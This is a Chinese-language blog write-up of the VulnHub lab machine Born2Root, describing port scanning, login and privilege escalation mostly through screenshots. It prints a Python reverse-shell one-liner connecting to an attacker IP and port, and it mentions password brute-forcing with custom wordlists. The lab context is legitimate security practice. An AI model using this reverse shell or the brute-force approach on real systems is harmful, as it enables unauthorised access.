---
title: "VulnHub · Born2Root"
published: 2024-10-11T13:30:00.000+00:00
description: "还是向virtualbox妥协了，这次这个问题出现在导入的地方，不是很好解决 发现有效信息： 但是不知道用户名，只能把首页上的用户名都试试了： 出现一个提示不支持的签名，这个之前遇到过，需要改一下配置文件： 好像登录上去了： 这次提权有点意"
category: "VulnHub"
tags: ["Linux"]
draft: false
lang: zh_CN
---
还是向virtualbox妥协了，这次这个问题出现在导入的地方，不是很好解决

## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透

![](./img-04.webp)

![](./img-05.webp)

发现有效信息：

![](./img-06.webp)

![](./img-07.webp)

但是不知道用户名，只能把首页上的用户名都试试了：

出现一个提示不支持的签名，这个之前遇到过，需要改一下配置文件：

![](./img-08.webp)

好像登录上去了：

![](./img-09.webp)

## 提权

这次提权有点意思，很多命令被禁用了，只手动挨个找，总于在查找计划任务时找到线索：

![](./img-10.webp)

先提权到jimmy用户吧：

```
import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("192.168.5.104",8888));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/bash","-i"]);
```

![](./img-11.webp)

发现SUID权限程序：

![](./img-12.webp)

但是使用了绝对路径，相关文件没有权限：

![](./img-13.webp)

后面无奈看了WP，结果还是爆破，当初直接爆破会不会更好呢，不同的是，这次cewl的密码本不太够了。实测john生成的不太好用，规则太死了：

需要生成特定的社工字典：

[https://www.bugku.com/mima/](https://www.bugku.com/mima/)

![](./img-14.webp)

然后爆破成功：

![](./img-15.webp)

这也是root密码：

![](./img-16.webp)